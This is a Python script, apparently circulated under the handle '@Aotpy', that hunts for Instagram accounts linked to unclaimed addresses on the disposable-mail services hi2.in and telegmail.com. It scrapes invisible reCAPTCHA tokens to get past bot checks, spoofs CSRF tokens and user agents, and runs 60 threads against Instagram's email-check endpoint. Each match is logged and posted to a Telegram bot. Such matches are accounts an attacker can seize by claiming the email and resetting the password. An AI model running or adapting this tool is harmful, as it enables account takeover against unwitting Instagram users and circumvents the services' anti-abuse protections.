
basic_ansi = {
    "black": "\033[30m", "red": "\033[31m", "green": "\033[32m",
    "yellow": "\033[33m", "blue": "\033[34m", "magenta": "\033[35m",
    "cyan": "\033[36m", "white": "\033[37m",

    "bright_black": "\033[90m", "bright_red": "\033[91m",
    "bright_green": "\033[92m", "bright_yellow": "\033[93m",
    "bright_blue": "\033[94m", "bright_magenta": "\033[95m",
    "bright_cyan": "\033[96m", "bright_white": "\033[97m",

    "reset": "\033[0m"
}

color_name = {
    "black": "\033[30m",
    "red": "\033[31m",
    "green": "\033[32m",
    "yellow": "\033[33m",
    "blue": "\033[34m",
    "magenta": "\033[35m",
    "cyan": "\033[36m",
    "white": "\033[37m",

    "bright_black": "\033[90m",
    "bright_red": "\033[91m",
    "bright_green": "\033[92m",
    "bright_yellow": "\033[93m",
    "bright_blue": "\033[94m",
    "bright_magenta": "\033[95m",   # HOT PINK
    "bright_cyan": "\033[96m",
    "bright_white": "\033[97m",

    # SPECIAL COLORS (256-color)
    "pink": "\033[38;5;205m",
    "light_pink": "\033[38;5;218m",
    "hot_pink": "\033[38;5;205m",
    "gold": "\033[38;5;220m",
    "golden": "\033[38;5;220m",
    "orange": "\033[38;5;208m",
    "sky_blue": "\033[38;5;117m",
    "neon_green": "\033[38;5;46m",
    "purple": "\033[38;5;93m",
    "violet": "\033[38;5;129m",
    "blood_red": "\033[38;5;196m",
    "lime": "\033[38;5;154m",
    "aqua": "\033[38;5;51m"
}

reset = "\033[0m"

def ansi256(code):
    return f"\033[38;5;{code}m"


ansi_256_popular = {
    "orange": ansi256(208),
    "dark_orange": ansi256(202),
    "gold": ansi256(220),
    "light_yellow": ansi256(226),
    "hot_pink": ansi256(205),
    "light_pink": ansi256(218),
    "violet": ansi256(129),
    "purple": ansi256(93),
    "neon_green": ansi256(46),
    "sky_blue": ansi256(117),
    "blood_red": ansi256(196),
    "sunset_red": ansi256(202),
    "silver": ansi256(250),
    "grey": ansi256(240),
    "white2": ansi256(255)
}

colors = {}

for code in range(0, 256):
    colors[code] = f"\033[38;5;{code}m"
    
colors = {}

for code in range(0, 256):
    colors[code] = f"\033[38;5;{code}m"   

reset = "\033[0m"   

#u can use only these colours in cfounts
cfonts_colors = [
    "black",
    "red",
    "green",
    "yellow",
    "blue",
    "magenta",
    "cyan",
    "white"
]




from cfonts import render 
colors = {}
for code in range(256):
    colors[code] = f"\033[38;5;{code}m"
reset = "\033[0m"

red = "\033[1m\033[31m"
green = "\033[1m\033[32m"
yellow = "\033[1m\033[33m"
blue = "\033[1m\033[34m"
cyan = "\033[1m\033[36m"
white = "\033[1m\033[37m"
reset = '\033[0m'
MAGENTA='\x1b[95m'

from user_agent import generate_user_agent
import requests as rq
import random,secrets
from threading import Thread    

work=not_insta=not_email=yes_email=0

token = input("🔑 Enter Bot Token ➜ ").strip()
chat_id = input("💬 Enter Chat ID  ➜ ").strip()

def send_Tg(mail):
    msg = f"""
╔══════════════════════╗
║      ✅ HIT FOUND     ║
╠══════════════════════╣
║ 📧 Email : {mail}
╠══════════════════════╣
║ 🔗 @Aotpy
╚══════════════════════╝
"""
    url = f"https://api.telegram.org/bot{token}/sendMessage"
    payload = {'chat_id': chat_id, 'text': msg, 'parse_mode': 'Markdown'}
    try:
        rq.post(url, data=payload)
    except Exception as e:
        print(f"{red}[!]{reset} Telegram error: {str(e)}")
    
def status():
    ui = f"""
╔══════════════════════════════════════╗
║        Tempmail Hit Status       ║
╠══════════════════════════════════════╣
║ ✅ HITS FOUND      ➜ {green}{work}{reset}
║ ❌ BAD INSTAGRAM   ➜ {red}{not_insta}{reset}
║ 📭 BAD EMAIL       ➜ {blue}{not_email}{reset}
║ 📧 VALID EMAIL     ➜ {yellow}{yes_email}{reset}
╠══════════════════════════════════════╣
║ Hit by @Aotpy -- : {red}{reset}
╚══════════════════════════════════════╝
"""
    print(ui)

def recaptcha():

    url = f"https://www.google.com/recaptcha/api2/anchor?ar=1&k=6LfEUPkgAAAAAKTgbMoewQkWBEQhO2VPL4QviKct&co=aHR0cHM6Ly9oaTIuaW46NDQz&hl=en&v=XrIDux0s7SoNe6_IHkjGC92W&size=invisible".split('?')[1]
    
    try:
        response = rq.get(f'https://www.google.com/recaptcha/enterprise/anchor?{url}', timeout=67)
        response.raise_for_status()  
        res = response.text.split('recaptcha-token" value="')[1].split('"')[0]
    except rq.RequestException as e:
        print(f"Error during request: {e}")
        return None
    
    try:
        reload_url = f'https://www.google.com/recaptcha/enterprise/reload'
        reload_data = {
            'v': url.split('v=')[1].split('&')[0],
            'reason': 'q',
            'c': res,
            'k': "6LfEUPkgAAAAAKTgbMoewQkWBEQhO2VPL4QviKct",
            'co': "aHR0cHM6Ly9oaTIuaW46NDQz",
            'hl': 'en',
            'size': 'invisible'
        }
        headers = {
            "User-Agent": "Mozilla/5.0",
            "Referer": f"https://www.google.com/recaptcha/enterprise/anchor?{url}",
            "Content-Type": "application/x-www-form-urlencoded"
        }
        reload_response = rq.post(reload_url, data=reload_data, headers=headers, timeout=67)
        reload_response.raise_for_status()  

        resp_token = reload_response.text.split('resp","')[1].split('"')[0]
        return resp_token
    except rq.RequestException as e:
        print(f"Error during reCAPTCHA reload request: {e}")
        return None

def hi2(prefix):
    url=f'https://hi2.in/api/custom'
    req_headers = {
        'accept': 'application/json, text/plain, */*',
        'authorization': 'Basic bnVsbA==',
        'content-type': 'application/x-www-form-urlencoded',
        'user-agent': 'Mozilla/5.0 (Linux; Android 6.0; Nexus 5 Build/MRA58N) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Mobile Safari/537.36',
        'referer': 'https://hi2.in/',
    }

    payload = {
    "domain": "@hi2.in",
    "prefix": prefix, 
    "recaptcha": recaptcha()
    }

    reques=rq.post(url=url,headers=req_headers,data=payload).text
    try:
        if 'address already taken' not in reques:
            return True   
        else:
            return False
    except Exception as e:
        return f'error occur: {e}'



def telegmail(prefix):
    url=f'https://hi2.in/api/custom'
    req_headers = {
        'accept': 'application/json, text/plain, */*',
        'authorization': 'Basic bnVsbA==',
        'content-type': 'application/x-www-form-urlencoded',
        'user-agent': 'Mozilla/5.0 (Linux; Android 6.0; Nexus 5 Build/MRA58N) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/141.0.0.0 Mobile Safari/537.36',
        'referer': 'https://hi2.in/',
    }
    payload={
    "domain": "@telegmail.com",
    "prefix": prefix,
    "recaptcha":recaptcha()
    
    }

    reques=rq.post(url=url,headers=req_headers,data=payload).text
    try:
        if 'address already taken' not in reques:
            return True   
        else:
            return False
    except Exception as e:
        return f'error occur: {e}'

def insta_check(mail):
    url = 'https://www.instagram.com/api/v1/web/accounts/check_email/'
    headers = {
        'X-Csrftoken': secrets.token_hex(16),
        'User-Agent': generate_user_agent(),
        'Content-Type': 'application/x-www-form-urlencoded',
        'Accept': '*/*',
        'Origin': 'https://www.instagram.com',
        'Referer': 'https://www.instagram.com/accounts/signup/email/',
        'Accept-Encoding': 'gzip, deflate, br',
        'Accept-Language': 'ar-IQ,ar;q=0.9,en-US;q=0.8,en;q=0.7',
    }
 
    data = {'email': mail}
    try:
        res = rq.post(url, headers=headers,data=data).text
        return "email_is_taken" in res
    except Exception as e:
        print(f"Instagram check failed: {e}")
        return False

def genprefix():
    char='abcdefghijklmnopqrstuvwxyz'
    lent=random.randint(6,7)
    name= ''.join(random.choices(char,k=lent))

    return name

def y(choose):  
    global work, not_insta, not_email, yes_email

    while True:
        prefix = genprefix()
        if choose == '1':
            x = hi2(prefix)
            email = f'{prefix}@hi2.in'
        elif choose == '2':
            x = telegmail(prefix)
            email = f'{prefix}@telegmail.com'
        else:
            x = hi2(prefix)
            email = f'{prefix}@hi2.in'

        if x:
            yes_email += 1
            status()
            if insta_check(email):
                work += 1
                status()
                print(f'{green}Hit found: {email}')
                with open('Tempmail.txt', 'a') as f:
                    f.write(email + '\n')
                send_Tg(email)
            else:
                not_insta += 1
                status()
        else:
            not_email += 1
            status()

if __name__ == '__main__':
    print(f'Which Domain You want to try:\n {reset} 1- Hi2\n{reset} 2- telegmail{reset}')
    choose = input(f'{reset} Choose 1 or 2 ').strip()

    for i in range(60):
        Thread(target=y, args=(choose,)).start()